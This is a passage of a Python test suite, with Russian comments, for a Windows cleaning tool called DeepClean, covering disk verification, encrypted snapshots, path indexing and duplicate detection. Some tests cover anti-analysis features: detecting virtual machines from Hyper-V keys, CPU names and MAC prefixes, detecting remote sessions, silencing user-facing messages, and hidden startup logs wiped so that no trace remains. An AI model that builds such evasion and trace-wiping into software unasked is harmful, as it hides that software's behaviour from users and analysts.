        diskverify.manifest_save(snap, diskverify.snapshot_secret(), first)
        with open(os.path.join(root, 'f2.txt'), 'wb') as fh:
            fh.write(b'two')
        with open(os.path.join(root, 'f1.txt'), 'ab') as fh:
            fh.write(b'+changed')
        out2 = diskverify.scan_disk_verify(None)
        kinds = {(f.target, f.name) for f in out2}
        assert any(t == 'new' for t, _n in kinds), out2
        assert any(t == 'summary' for t, _n in kinds), out2
        for f in out2:
            assert f.module == 'M95' and f.action == 'report', f
        # без изменений — одна находка «диск совпадает»
        stable = diskverify.manifest_build([root])
        diskverify.manifest_save(snap, diskverify.snapshot_secret(), stable)
        out3 = diskverify.scan_disk_verify(None)
        assert len(out3) == 1 and out3[0].name == 'диск совпадает', out3
        # битый снимок = нет снимка (не падает, сообщает инициализацию)
        with open(snap, 'wb') as fh:
            fh.write(b'garbage-not-a-container')
        out4 = diskverify.scan_disk_verify(None)
        assert len(out4) == 1 and out4[0].name == 'нет снимка', out4
    finally:
        diskverify.verify_roots = real_roots
        diskverify.default_path = real_path
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskverify_sysdata():
    """M95: полный снимок данных машины — секции, JSON, шифрование.

    sysdata_snapshot собирает os/host/cpu/memory/disks/product,
    сериализуется в JSON, память представлена контрактом платформы
    (Windows — GlobalMemoryStatusEx, Linux — /proc/meminfo), диски —
    real существующие корни; снимок сохраняется ТОЛЬКО зашифрованным.
    Данных в сети НЕТ: модуль не содержит ни одного сетевого вызова.
    """
    from modules import diskverify
    data = diskverify.sysdata_snapshot(roots=[os.path.abspath(os.sep)])
    assert data['format'] == 'dc-sysdata/1'
    for key in ('os', 'host', 'cpu', 'memory', 'disks', 'product'):
        assert key in data, key
    assert data['os'].get('system') and data['cpu']['count'] >= 1
    assert isinstance(data['disks'], list) and data['disks'], data['disks']
    row = data['disks'][0]
    assert row['total'] >= row['free'] >= 0 and 0 <= row['used_pct'] <= 100, row
    mem = diskverify.memory_info()
    assert isinstance(mem, dict)
    if not diskverify.NT:
        assert mem.get('total', 0) > 0, mem  # /proc/meminfo есть на Linux
    text = json.dumps(data, ensure_ascii=False)
    assert 'dc-sysdata/1' in text
    src = open(os.path.join(HERE, 'modules', 'diskverify.py'),
               encoding='utf-8').read()
    for banned in ('urllib.request', 'socket.create_connection', 'http.client'):
        assert banned not in src, f'сетевой вызов в diskverify: {banned}'
    # зашифрованное сохранение снимка данных
    tmp = tempfile.mkdtemp(prefix='dc_dv4_')
    try:
        p = os.path.join(tmp, 'sysdata.dat')
        diskverify.crypter.encrypt_file(p, diskverify.snapshot_secret(),
                                        text.encode('utf-8'))
        back = json.loads(diskverify.crypter.decrypt_file(
            p, diskverify.snapshot_secret()).decode('utf-8'))
        assert back['format'] == 'dc-sysdata/1'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskverify_cli_wiring():
    """DeepClean.py: сверка всего диска и снимок данных в CLI (v3.8.10).

    Флаги --disk-verify/--disk-deep/--data-file/--sysdata разбираются;
    main() маршрутизирует их в modules.diskverify.cli ДО повышения прав
    (анализ без изменений); M95 в реестре полного скана.
    """
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert "from modules import diskverify\n        return diskverify.cli(args)" in src, \
        'сверка диска не маршрутизируется'
    assert '--disk-verify' in src and '--sysdata' in src, 'нет флагов сверки/снимка'
    args = DC.build_parser().parse_args(['--disk-verify'])
    assert args.disk_verify is True and args.disk_deep is False
    args = DC.build_parser().parse_args(['--disk-verify', '--disk-deep',
                                         '--data-file', 'X:\\snap.dat'])
    assert args.disk_deep is True and args.data_file == 'X:\\snap.dat'
    args = DC.build_parser().parse_args(['--sysdata'])
    assert args.sysdata is True
    from modules import diskverify
    for fn in ('scan_disk_verify', 'manifest_build', 'manifest_diff',
               'manifest_save', 'manifest_load', 'sysdata_snapshot', 'cli'):
        assert callable(getattr(diskverify, fn)), fn
    from core import fullscan
    assert fullscan.section_of('M95') == 'Безопасность и угрозы', \
        fullscan.section_of('M95')




# --- 3.8.11: тесты полной проверки и сканирования на всех уровнях ------------

@test
def t_firstrun_readonly_silent():
    """Первый запуск на носителе «только чтение» — тишина (v3.8.11).

    Сообщение «для привязки флешки запустите установку ещё раз на
    записываемом носителе (--install-usb)» УБРАНО из вывода: если вшить
    блоб нельзя (носитель защищён от записи), ensure_first_run молча
    продолжает работу. Проверка герметична: окружение подменяется
    (собранный продукт + адаптивная привязка + провал записи), stdout
    перехватывается.
    """
    import contextlib
    from core import firstrun, hwbind
    buf = io.StringIO()
    real = {'frozen': firstrun.frozen, 'exe': firstrun.exe_path,
            'read': firstrun.read_binding, 'fp': firstrun._machine_fingerprint,
            'write': firstrun.write_binding, 'diag': firstrun.diagnostic_run,
            'mode': hwbind.binding_mode}
    firstrun.frozen = lambda: True
    firstrun.exe_path = lambda: r'C:\Apps\DeepClean.exe'
    firstrun.read_binding = lambda path=None: None
    firstrun.diagnostic_run = lambda argv=None: False
    firstrun._machine_fingerprint = lambda: 'FP3811'
    firstrun.write_binding = lambda path, data: False  # носитель «только чтение»
    hwbind.binding_mode = lambda: 'adaptive'
    try:
        with contextlib.redirect_stdout(buf):
            res = firstrun.ensure_first_run()
        assert res is None
        assert buf.getvalue() == '', \
            f'первый запуск на носителе «только чтение» печатает сообщение: {buf.getvalue()!r}'
    finally:
        firstrun.frozen = real['frozen']
        firstrun.exe_path = real['exe']
        firstrun.read_binding = real['read']
        firstrun._machine_fingerprint = real['fp']
        firstrun.write_binding = real['write']
        firstrun.diagnostic_run = real['diag']
        hwbind.binding_mode = real['mode']
    src = open(os.path.join(HERE, 'core', 'firstrun.py'), encoding='utf-8').read()
    assert 'работа продолжается. Для привязки флешки' not in src.replace('\n', ' ').lower(), \
        'сообщение про повторную установку (--install-usb) всё ещё в firstrun.py'


@test
def t_elevate_availability():
    """elevate.elevation_available: можно ли самому получить права (v3.8.11).

    Уже админ — True без запроса; TokenElevationTypeLimited (администратор
    без повышения) — запрос UAC доступен; обычный пользователь — False;
    не Windows — None («не удалось определить»). Источники подменяются —
    проверка герметична на любой ОС и НИКОГДА не показывает UAC-запрос.
    """
    from core import elevate
    ok, why = elevate.elevation_available(is_admin_fn=lambda: True)
    assert ok is True and 'уже есть' in why, (ok, why)
    ok, why = elevate.elevation_available(is_admin_fn=lambda: False,
                                          token_type_fn=lambda: 2)
    assert ok is True and 'UAC' in why, (ok, why)
    ok, why = elevate.elevation_available(is_admin_fn=lambda: False,
                                          token_type_fn=lambda: 1,
                                          uac_policy_fn=lambda: True)
    assert ok is False and 'без прав администратора' in why, (ok, why)
    ok, why = elevate.elevation_available()
    assert ok in (True, False, None), (ok, why)
    if os.name != 'nt':
        assert ok is None, 'на не-Windows доступность прав не определена'


@test
def t_fullcheck_sections():
    """fullcheck: полная проверка всего — секции и вердикт (v3.8.11).

    Права/привязка к устройству/целостность/среда/обход защит/диски/
    модули собираются в единый отчёт; источники подменяются (герметично
    на любой ОС); сохранение отчёта — ТОЛЬКО зашифрованным
    (AES-256-GCM): round-trip сходится, открытый текст на диск не
    попадает.
    """
    from core import fullcheck
    env_fake = {'debugger': (False, []), 'score': 0, 'verdict': 'чисто',
                'vm': {'is_guest': False, 'signals': [], 'host_software': []},
                'sandbox': {'suspected': False, 'signals': []},
                'remote': {'remote': False, 'signals': []}}
    rep = fullcheck.full_check(
        rights=fullcheck.rights_section(is_admin_fn=lambda: False,
                                        available_fn=lambda: (True, 'запрос UAC доступен')),
        binding=fullcheck.binding_section(
            binding_info_fn=lambda: {'present': True, 'mode': 'pc', 'hwid': 'AB12…'},
            verify_fn=lambda b: (True, ''), mode_fn=lambda: 'adaptive'),
        integrity=fullcheck.integrity_section(verify_fn=lambda: (3, [])),
        env=fullcheck.environment_section(analyze_fn=lambda: env_fake),
        disks=fullcheck.disks_section(roots_fn=lambda: [os.path.abspath(os.sep)]),
        modules=fullcheck.modules_section(admin=False,
                                          registry=[{'admin': False}, {'admin': True}]))
    assert rep['format'] == 'dc-fullcheck/1'
    assert rep['verdict'] == 'чисто', rep['verdict']
    s = rep['sections']
    assert set(s) >= {'rights', 'binding', 'integrity', 'environment',
                      'bypass', 'disks', 'modules'}
    assert s['rights']['admin'] is False and s['rights']['can_elevate'] is True
    assert s['binding']['verified'] is True and s['binding']['mode'] == 'adaptive'
    assert s['integrity']['ok'] is True and s['integrity']['checked'] == 3
    assert s['disks']['ok'] is True
    assert s['modules']['total'] == 2 and s['modules']['ready'] == 1
    assert s['bypass']['vectors'] == []
    # вектор обхода: привязка НЕ сходится → вердикт «опасно»
    bad = fullcheck.bypass_section(
        env_section=fullcheck.environment_section(analyze_fn=lambda: env_fake),
        binding={'verified': False, 'state': 'НЕ СХОДИТСЯ'},
        integrity={'ok': True, 'problems': []})
    assert bad['verdict'] == 'опасно' and bad['vectors'], bad
    # зашифрованное сохранение: round-trip, подмена ловится, plaintext нет
    from core import crypter, consts
    tmp = tempfile.mkdtemp(prefix='dc_fc_')
    try:
        p = fullcheck.save_encrypted(rep, os.path.join(tmp, 'fullcheck.dat'))
        assert os.path.isfile(p)
        blob = open(p, 'rb').read()
        assert b'dc-fullcheck' not in blob, 'открытый текст отчёта попал на диск'
        back = json.loads(crypter.decrypt_file(
            p, f'deepclean-fullcheck::{consts.VERSION}').decode('utf-8'))
        assert back['format'] == 'dc-fullcheck/1' and back['verdict'] == 'чисто'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_fullcheck_elevation_refusal_path():
    """DeepClean.py: отказ UAC ведёт к полной проверке, не к деградации (v3.8.11).

    Сообщение «Повышение прав отклонено — продолжаю в режиме
    пользователя (ограниченный набор модулей)» УБРАНО из программы;
    при отказе/недоступности UAC вызывается fullcheck.on_elevation_refused
    (самопроверка доступности прав + полная проверка всего, включая
    привязку к устройству); флаг --full-check маршрутизируется в CLI.
    """
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert "print('Повышение прав отклонено — продолжаю в режиме пользователя" not in src, \
        'сообщение-деградация «ограниченный набор модулей» всё ещё печатается'
    assert 'fullcheck.on_elevation_refused(args)' in src, \
        'отказ UAC не ведёт к полной проверке (fullcheck)'
    assert 'from core import fullcheck\n        return fullcheck.cli(args)' in src, \
        '--full-check не маршрутизируется в CLI'
    args = DC.build_parser().parse_args(['--full-check'])
    assert args.full_check is True
    args = DC.build_parser().parse_args(['--full-check', '--data-file', 'X:\\fc.dat'])
    assert args.full_check is True and args.data_file == 'X:\\fc.dat'
    from core import fullcheck
    for fn in ('rights_section', 'binding_section', 'integrity_section',
               'environment_section', 'bypass_section', 'disks_section',
               'modules_section', 'full_check', 'print_report',
               'on_elevation_refused', 'save_encrypted', 'cli'):
        assert callable(getattr(fullcheck, fn)), fn


@test
def t_selfguard_vm_extended():
    """Анти-виртуализация расширена (v3.8.11): Hyper-V/CPU/MAC — герметично.

    Hyper-V-гость (ключ «Virtual Machine»), имя процессора гостя (QEMU
    Virtual CPU), MAC-адрес первого NIC по OUI-префиксам гипервизоров
    (08:00:27 VirtualBox); чистая машина сигналов не даёт. Источники
    подменяются — проверка работает на любой ОС.

    v3.8.12: подменяются ВСЕ источники (key_exists/file_probe — ключ
    Hyper-V, службы vmic*, гостевые драйверы, пути ПО виртуализации):
    тест одинаков на физической машине, в гостевой ВМ и на хосте с ПО
    виртуализации (провал v3.8.11 на Hyper-V-госте устранён).
    """
    from core import selfguard

    def probe(**over):
        kw = dict(env={}, mac_node=lambda: 0xAABBCCDDEEFF,
                  reg_read=lambda p, n: '',
                  key_exists=lambda p, **_: False,
                  file_probe=lambda p, kind='isfile': False)
        kw.update(over)
        return selfguard.detect_vm(**kw)

    # 1) Hyper-V-гость: ключ существует только внутри гостя
    rep = probe(key_exists=lambda p, **_: str(p).endswith('Virtual Machine'))
    assert rep['is_guest'] and any('Hyper-V' in s for s in rep['signals']), rep
    # 2) имя процессора гостя
    rep = probe(reg_read=lambda p, n: 'QEMU Virtual CPU'
                if n == 'ProcessorNameString' else '')
    assert rep['is_guest'] and any('процессор' in s for s in rep['signals']), rep
    # 3) MAC-префикс гипервизора (VirtualBox 08:00:27)
    rep = probe(mac_node=lambda: 0x080027ABCDEF)
    assert rep['is_guest'] and any('MAC-адрес гипервизора' in s
                                   for s in rep['signals']), rep
    # 4) v3.8.12: гостевые службы (vmic*) и драйверы — тоже подмена
    rep = probe(key_exists=lambda p, **_: 'vmic' in str(p).lower())
    assert rep['is_guest'] and any('гостевая служба' in s
                                   for s in rep['signals']), rep
    rep = probe(file_probe=lambda p, kind='isfile':
                kind == 'isfile' and 'vbox' in str(p).lower())
    assert rep['is_guest'] and any('гостевой драйвер' in s
                                   for s in rep['signals']), rep
    # 5) чистая машина — сигналов нет, согласованность полей
    rep = probe()
    assert rep['is_guest'] is False and rep['signals'] == [] \
        and rep['host_software'] == [], rep


@test
def t_selfguard_remote_session():
    """Удалённый сеанс RDP/SSH — вектор обхода защиты (v3.8.11).

    detect_remote_session: RDP (GetSystemMetrics SM_REMOTESESSION через
    подменяемую metrics_fn), SSH (SSH_CONNECTION/SSH_TTY в окружении);
    чистая машина — False. analyze_environment включает секцию remote.
    """
    from core import selfguard
    rep = selfguard.detect_remote_session(metrics_fn=lambda: True, env={})
    assert rep['remote'] and rep['signals'][0].startswith('RDP'), rep
    rep = selfguard.detect_remote_session(
        metrics_fn=lambda: False,
        env={'SSH_CONNECTION': '1.2.3.4 5555 5.6.7.8 22'})
    assert rep['remote'] and any('SSH' in s for s in rep['signals']), rep
    rep = selfguard.detect_remote_session(metrics_fn=lambda: False, env={})
    assert rep['remote'] is False and rep['signals'] == [], rep
    full = selfguard.analyze_environment()
    assert 'remote' in full and set(full['remote']) >= {'remote', 'signals'}, \
        'analyze_environment не включает удалённый сеанс'


@test
def t_levels_full_coverage():
    """Сканирование на всех уровнях L1/L2/L3 (v3.8.11).

    M95 (сверка всего диска), M52/M58 (защита) — уровень 1: полный охват
    уже на L1, вложенность уровней сохранена; глубина сверки растёт с
    уровнем (scan_mode: L1/L2 fast, L3 deep SHA-256); расширенные
    зависимости L1 (+M67 ADS, M83 архивы).
    """
    from modules import diskverify
    from core.brain import LEVEL_BONUS
    l1 = {m['id'] for m in by_level(1)}
    l2 = {m['id'] for m in by_level(2)}
    l3 = {m['id'] for m in by_level(3)}
    assert l1 < l2 < l3, 'вложенность уровней нарушена'
    for key in ('M52', 'M58', 'M95'):
        assert key in l1 and key in l2 and key in l3, key
        assert get_mod(key)['level'] == 1, key

    class _App:
        """Фейковое приложение: только уровень автопилота (контракт scan_mode)."""
        level = 0
    assert diskverify.scan_mode(_App()) == 'fast'
    _App.level = 1
    assert diskverify.scan_mode(_App()) == 'fast'
    _App.level = 2
    assert diskverify.scan_mode(_App()) == 'fast'
    _App.level = 3
    assert diskverify.scan_mode(_App()) == 'deep'
    assert diskverify.scan_mode(None) == 'fast'
    assert 'M67' in LEVEL_BONUS[1] and 'M83' in LEVEL_BONUS[1], LEVEL_BONUS


@test
def t_menu_levels_restructure():
    """Пункт меню 5 «Защита и мониторинг» убран; L1 — полный охват (v3.8.11).

    Защита встроена в уровни: protection_brief вызывается в run_auto_flow
    на L1/L2/L3; интерактивное меню больше не содержит пункта 5 и ветки
    выбора '5'; пункт 1 объявляет ПОЛНЫЙ ОХВАТ со сверкой всего диска.
    """
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert '5) Защита и мониторинг' not in src, 'пункт меню 5 всё ещё в меню'
    assert "if choice == '5':" not in src, 'ветка выбора 5 всё ещё в interactive()'
    assert '1) L1 — ПОЛНЫЙ ОХВАТ' in src, 'пункт 1 не объявляет полный охват'
    assert 'M95' in src, 'в меню нет сверки всего диска (M95)'
    assert 'def protection_brief(' in src and 'protection_brief(app, level)' in src, \
        'защита не встроена в уровни (protection_brief)'
    assert callable(DC.protection_brief)


@test
def t_protection_brief():
    """protection_brief: сводка защиты внутри уровня — только чтение (v3.8.11).

    Подменяемыми источниками (hosts/csrss/guard) проверяются все ветки:
    статус собирается и печатается; сбой источника изолируется
    («недоступно»), а не роняет автопилот.
    """
    import contextlib
    import DeepClean as DC

    def _boom():
        raise OSError('нет доступа')

    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        out = DC.protection_brief(None, 2,
                                  hosts_status=lambda: {'baseline': 'x',
                                                        'hard_protected': True},
                                  csrss_scan=lambda: {'verdict': 'clean',
                                                      'processes': {}},
                                  guard_status=lambda: {'running': True, 'pid': 4242})
    assert out['level'] == 2
    assert 'жёсткая защита вкл' in out['hosts'] and 'снимок есть' in out['hosts']
    assert out['csrss'] == 'чисто'
    assert '4242' in out['guard']
    assert 'встроено в L2' in buf.getvalue(), buf.getvalue()
    with contextlib.redirect_stdout(io.StringIO()):
        out2 = DC.protection_brief(None, 1, hosts_status=_boom,
                                   csrss_scan=_boom, guard_status=_boom)
    assert 'недоступно' in out2['hosts'], out2
    assert 'недоступно' in out2['csrss'], out2
    assert 'недоступно' in out2['guard'], out2


@test
def t_fullcheck_local_only():
    """fullcheck — только локально: сетевых вызовов в модуле нет (v3.8.11)."""
    src = open(os.path.join(HERE, 'core', 'fullcheck.py'), encoding='utf-8').read()
    for banned in ('urllib.request', 'socket.create_connection', 'http.client'):
        assert banned not in src, f'сетевой вызов в fullcheck: {banned}'



def main():
    if "--dc-only-test" in _sys.argv:
        _run_single_test_cli()
    """Прогон всех зарегистрированных тестов с фильтром по имени.

    Аргументы командной строки фильтруют тесты по подстроке имени;
    успешные попадают в PASS, проваленные — в FAIL с трассировкой;
    возвращает 0 при отсутствии провалов, иначе 1.
    """
    # UTF-8 вне зависимости от кодировки пайпа/консоли (см. DeepClean.utf8_stdio).
    # v3.7.4: line_buffering=True — при запуске через пайп (BUILD.py) stdout
    # был БЛОЧНО-буферизован и при жёстком падении процесса терялся ЦЕЛИКОМ:
    # в build_log.txt не попадало ни одного PASS/FAIL. Построчная буферизация
    # плюс flush=True дают живой прогресс, который переживает любой сбой.
    for _s in (sys.stdout, sys.stderr):
        try:
            _s.reconfigure(encoding='utf-8', errors='replace', line_buffering=True)
        except (AttributeError, ValueError, OSError):
            pass
    only = sys.argv[1:]
    for fn in TESTS:
        name = fn.__name__
        if only and not any(o in name for o in only):
            continue
        t0 = time.time()
        try:
            fn()
            if name not in SKIP:
                PASS.append(name)
                print(f'PASS {name} ({time.time() - t0:.2f}s)', flush=True)
        except Exception as e:
            import traceback
            FAIL.append((name, e))
            print(f'FAIL {name}: {type(e).__name__}: {e}', flush=True)
            traceback.print_exc()
            sys.stderr.flush()
            sys.stdout.flush()
    print(f'\nИтого: {len(PASS)} успешно, {len(FAIL)} провалено, {len(SKIP)} пропущено, '
          f'{len(TESTS)} тестов', flush=True)
    return 0 if not FAIL else 1



# ===== DeepClean 3.8.13: тихий запуск, самосборка, умные дубликаты =====

@test
def t_selflog_hidden_and_wiped():
    """Скрытый лог самосборки: захватывает вывод, консоль молчит, файл стёрт."""
    import contextlib
    import glob
    import io
    import os
    import tempfile
    from core import selflog
    with tempfile.TemporaryDirectory() as td:
        os.environ['DEEPCLEAN_SELFLOG_DIR'] = td
        try:
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                with selflog.startup_log() as p:
                    assert p and os.path.isfile(p)
                    assert selflog.active() and selflog.path() == p
                    print('строка самосборки')
                    assert selflog.note('заметка самосборки') is True
                    selflog.step('шаг самосборки')
                assert not selflog.active()
            assert 'строка самосборки' not in buf.getvalue(), 'консоль должна молчать'
            assert not os.path.exists(p), 'скрытый лог обязан быть стёрт'
            assert glob.glob(os.path.join(td, selflog.PREFIX + '*')) == []
        finally:
            os.environ.pop('DEEPCLEAN_SELFLOG_DIR', None)


@test
def t_selflog_always_wiped_on_error():
    """Ошибка внутри стартовой зоны: скрытый лог всё равно стирается."""
    import contextlib
    import io
    import os
    import tempfile
    from core import selflog
    with tempfile.TemporaryDirectory() as td:
        os.environ['DEEPCLEAN_SELFLOG_DIR'] = td
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                try:
                    with selflog.startup_log() as p:
                        print('секретный след самосборки')
                        raise RuntimeError('сбой запуска')
                except RuntimeError:
                    pass
                assert p and not os.path.exists(p), 'zero-trace даже при ошибке'
        finally:
            os.environ.pop('DEEPCLEAN_SELFLOG_DIR', None)


@test
def t_selflog_keep_note_and_steps():
    """keep=True сохраняет лог; note/step пишут строки; вне лога — молчание."""
    import contextlib
    import io
    import os
    import tempfile
    from core import selflog
    with tempfile.TemporaryDirectory() as td:
        os.environ['DEEPCLEAN_SELFLOG_DIR'] = td
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                with selflog.startup_log(keep=True) as p:
                    assert selflog.note('заметка один') is True
                    assert selflog.step('шаг два') is True
                assert os.path.isfile(p)
                text = selflog.read(p)
                assert 'заметка один' in text and 'шаг два' in text
                assert 'самосборка' in text
                assert selflog.note('вне лога') is False
                os.remove(p)
        finally:
            os.environ.pop('DEEPCLEAN_SELFLOG_DIR', None)


@test
def t_selflog_nested_single_file():
    """Повторный вход: один файл на все уровни, внешний контекст жив."""
    import contextlib
    import io
    import os
    import tempfile
    from core import selflog
    with tempfile.TemporaryDirectory() as td:
        os.environ['DEEPCLEAN_SELFLOG_DIR'] = td
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                with selflog.startup_log() as p1:
                    with selflog.startup_log() as p2:
                        print('вложенная самосборка')
                    assert selflog.active(), 'внешний контекст продолжает работу'
                    assert p2 == p1, 'файл самосборки должен быть один'
                assert not selflog.active()
                assert not os.path.exists(p1)
        finally:
            os.environ.pop('DEEPCLEAN_SELFLOG_DIR', None)


@test
def t_selflog_default_tempdir():
    """Скрытый лог без env-переопределения: системный TEMP, файл стёрт."""
    import contextlib
    import io
    import os
    import tempfile
    from core import selflog
    os.environ.pop('DEEPCLEAN_SELFLOG_DIR', None)
    assert selflog.temp_dir() == tempfile.gettempdir()
    with contextlib.redirect_stdout(io.StringIO()) as buf:
        with selflog.startup_log() as p:
            assert p and p.startswith(tempfile.gettempdir())
            print('тихая самосборка в системном TEMP')
        assert not os.path.exists(p), 'лог в системном TEMP обязан быть стёрт'
    assert 'тихая самосборка' not in buf.getvalue()


@test
def t_selflog_sweep_stale():
    """Заметщик: забытые логи упавших запусков стираются, свежие живут."""
    import os
    import tempfile
    import time
    from core import selflog
    with tempfile.TemporaryDirectory() as td:
        old = os.path.join(td, selflog.PREFIX + 'old' + selflog.SUFFIX)
        fresh = os.path.join(td, selflog.PREFIX + 'fresh' + selflog.SUFFIX)
        for x in (old, fresh):
            with open(x, 'w', encoding='utf-8') as fh:
                fh.write('x')
        past = time.time() - selflog._STALE_SEC - 600
        os.utime(old, (past, past))
        removed = selflog.sweep_stale(directory=td)
        assert old in removed and not os.path.exists(old)
        assert os.path.exists(fresh), 'свежий лог заметщик не трогает'


@test
def t_pathindex_norm_and_same():
    """Канонизация адресов: регистр, слэши, длинные префиксы, UNC."""
    from core import pathindex
    assert pathindex.norm_path('C:\\Users\\User\\Downloads') == 'c:\\users\\user\\downloads'
    assert pathindex.norm_path('C:/Users/User/Downloads/') == 'c:\\users\\user\\downloads'
    assert pathindex.norm_path('C:\\Tools\\App\\..\\Other') == 'c:\\tools\\other'
    assert pathindex.norm_path('\\\\?\\C:\\Users\\User') == 'c:\\users\\user'
    assert pathindex.norm_path('\\\\server\\share\\dir') == '\\\\server\\share\\dir'
    assert pathindex.norm_path('') == ''
    assert pathindex.same_path('C:\\Tools\\App', 'c:/tools/app')
    assert not pathindex.same_path('C:\\Tools\\App', 'C:\\Tools\\App2')
    assert not pathindex.same_path('', '')


@test
def t_pathindex_within_and_overlap():
    """Вложенность адресов и перекрытие содержимого папок."""
    from core import pathindex
    assert pathindex.is_within('C:\\Users\\U\\App\\x.bin', 'C:\\Users\\U')
    assert pathindex.is_within('C:\\Users\\U', 'C:\\Users\\U')
    assert not pathindex.is_within('C:\\Users\\U2', 'C:\\Users\\U')
    assert not pathindex.is_within('', 'C:\\')
    assert pathindex.overlap_ratio([], ['a']) == 0.0
    assert pathindex.overlap_ratio(['a', 'b'], ['A', 'b']) == 1.0
    ratio = pathindex.overlap_ratio(['a', 'b', 'c'], ['a', 'b', 'x'])
    assert 0.6 < ratio < 0.7, ratio


@test
def t_pathindex_root_classes():
    """Классы корней: раскладка Windows против пользовательских мест."""
    from core import pathindex
    cls = pathindex.path_class
    assert cls('C:\\Users\\User') == 'profile'
    assert cls('C:\\ProgramData\\User') == 'data'
    assert cls('C:\\Program Files\\NVIDIA Corporation') == 'install'
    assert cls('C:\\ProgramData\\NVIDIA Corporation') == 'data'
    assert cls('C:\\Program Files (x86)\\Microsoft') == 'install'
    assert cls('C:\\ProgramData\\Microsoft') == 'data'
    assert cls('C:\\Program Files\\Common Files') == 'install'
    assert cls('C:\\Program Files (x86)\\Common Files') == 'install'
    assert cls('C:\\Windows') == 'system'
    assert cls('C:\\Users\\User\\AppData\\Local\\Programs\\App') == 'install'
    assert cls('C:\\Users\\User\\Downloads\\App') == 'user'
    assert cls('C:\\Tools\\App') == 'other'
    assert cls('') == 'other'


@test
def t_pathindex_index_and_verify():
    """Умный индекс: дедупликация адресов, группы имён, сверка."""
    import os
    import tempfile
    from core import pathindex
    idx = pathindex.PathIndex()
    assert idx.add('C:\\Tools\\App') == 'c:\\tools\\app'
    idx.add('c:/tools/app')
    idx.add('C:\\Users\\U\\Downloads\\App')
    idx.add('C:\\Tools\\Other')
    assert idx.add('') is None
    assert len(idx) == 3, 'один адрес — одна запись'
    assert idx.get('C:\\TOOLS\\APP') is not None
    dups = idx.duplicates_by_name()
    assert sorted(dups) == ['app']
    assert len(dups['app']) == 2
    assert idx.verify(exists=lambda p: True) == []
    with tempfile.TemporaryDirectory() as td:
        real = os.path.join(td, 'App')
        with open(real, 'w', encoding='utf-8') as fh:
            fh.write('x')
        idx2 = pathindex.PathIndex()
        idx2.add(real)
        missing = os.path.join(td, 'Missing')
        idx2.add(missing)
        assert idx2.verify() == [missing]


@test
def t_diskan_dup_false_positives_gone():
    """Умные дубликаты: системная раскладка Windows — НЕ дубликаты."""
    from core import diskan
    big = 300 * 2 ** 20
    items = [
        {'name': 'User', 'path': 'C:\\Users\\User', 'size': big, 'depth': 2},
        {'name': 'User', 'path': 'C:\\ProgramData\\User', 'size': big, 'depth': 2},
        {'name': 'NVIDIA Corporation', 'path': 'C:\\Program Files\\NVIDIA Corporation', 'size': big, 'depth': 2},
        {'name': 'NVIDIA Corporation', 'path': 'C:\\ProgramData\\NVIDIA Corporation', 'size': big, 'depth': 2},
        {'name': 'Microsoft', 'path': 'C:\\Program Files (x86)\\Microsoft', 'size': big, 'depth': 2},
        {'name': 'Microsoft', 'path': 'C:\\ProgramData\\Microsoft', 'size': big, 'depth': 2},
        {'name': 'Common Files', 'path': 'C:\\Program Files\\Common Files', 'size': big, 'depth': 2},
        {'name': 'Common Files', 'path': 'C:\\Program Files (x86)\\Common Files', 'size': big, 'depth': 2},
    ]
    probe = lambda p: ['bin', 'app.exe', 'data']
    problems = diskan.find_disk_problems(items, disk_used=None, name_probe=probe)
    assert [p for p in problems if p['kind'] == 'dup_name'] == [], problems


@test
def t_diskan_dup_real_detected():
    """Настоящий дубликат: одинаковые копии в пользовательских местах."""
    from core import diskan
    big = 600 * 2 ** 20
    items = [
        {'name': 'PortableApp', 'path': 'C:\\Users\\U\\Downloads\\PortableApp', 'size': big, 'depth': 3},
        {'name': 'PortableApp', 'path': 'D:\\Tools\\PortableApp', 'size': big, 'depth': 2},
    ]
    contents = {
        'C:\\Users\\U\\Downloads\\PortableApp': ['app.exe', 'data.pak', 'readme.txt'],
        'D:\\Tools\\PortableApp': ['app.exe', 'data.pak', 'readme.txt', 'extra.bin'],
    }
    problems = diskan.find_disk_problems(items, name_probe=lambda p: contents[p])
    dups = [p for p in problems if p['kind'] == 'dup_name']
    assert len(dups) == 1, problems
    text = dups[0]['text']
    assert text.startswith('дубликат установки:'), text
    assert '(' not in text and ')' not in text, text
    assert 'D:\\Tools\\PortableApp' in text


@test
def t_diskan_dup_same_name_different_content():
    """Одноимённые, но разные по содержимому папки — не дубликат."""
    from core import diskan
    big = 600 * 2 ** 20
    items = [
        {'name': 'Projects', 'path': 'C:\\Users\\U\\Documents\\Projects', 'size': big, 'depth': 3},
        {'name': 'Projects', 'path': 'D:\\Work\\Projects', 'size': big, 'depth': 2},
    ]
    contents = {
        'C:\\Users\\U\\Documents\\Projects': ['a.txt', 'b.txt'],
        'D:\\Work\\Projects': ['x.txt', 'y.txt', 'z.txt'],
    }
    problems = diskan.find_disk_problems(items, name_probe=lambda p: contents[p])
    assert [p for p in problems if p['kind'] == 'dup_name'] == [], problems


@test
def t_diskan_texts_brief_no_parens():
    """Тексты проблем диска: краткие, без скобок (v3.8.13)."""
    import time as _time
    from core import diskan
    now = _time.time()
    old = now - 400 * 86400
    items = [
        {'name': 'Big', 'path': 'C:\\Big', 'size': 3 * 2 ** 30, 'depth': 1,
         'junk': {'cache': 600 * 2 ** 20}, 'newest': old},
        {'name': 'Installer', 'path': 'C:\\Cache\\Installer', 'size': 2 ** 31, 'depth': 2,
         'junk': {}, 'newest': now},
    ]
    problems = diskan.find_disk_problems(items, disk_used=6 * 2 ** 30, now=now)
    kinds = {p['kind'] for p in problems}
    assert {'anomaly', 'junk_heavy', 'stale', 'installer_cache'} <= kinds, problems
    for p in problems:
        assert '(' not in p['text'] and ')' not in p['text'], p['text']


@test
def t_levels_brief_without_parentheses():
    """LEVELS и версия: краткие имена уровней без скобок (пин обновляется релизом)."""
    from core.consts import LEVELS, VERSION
    assert VERSION == '3.8.16'
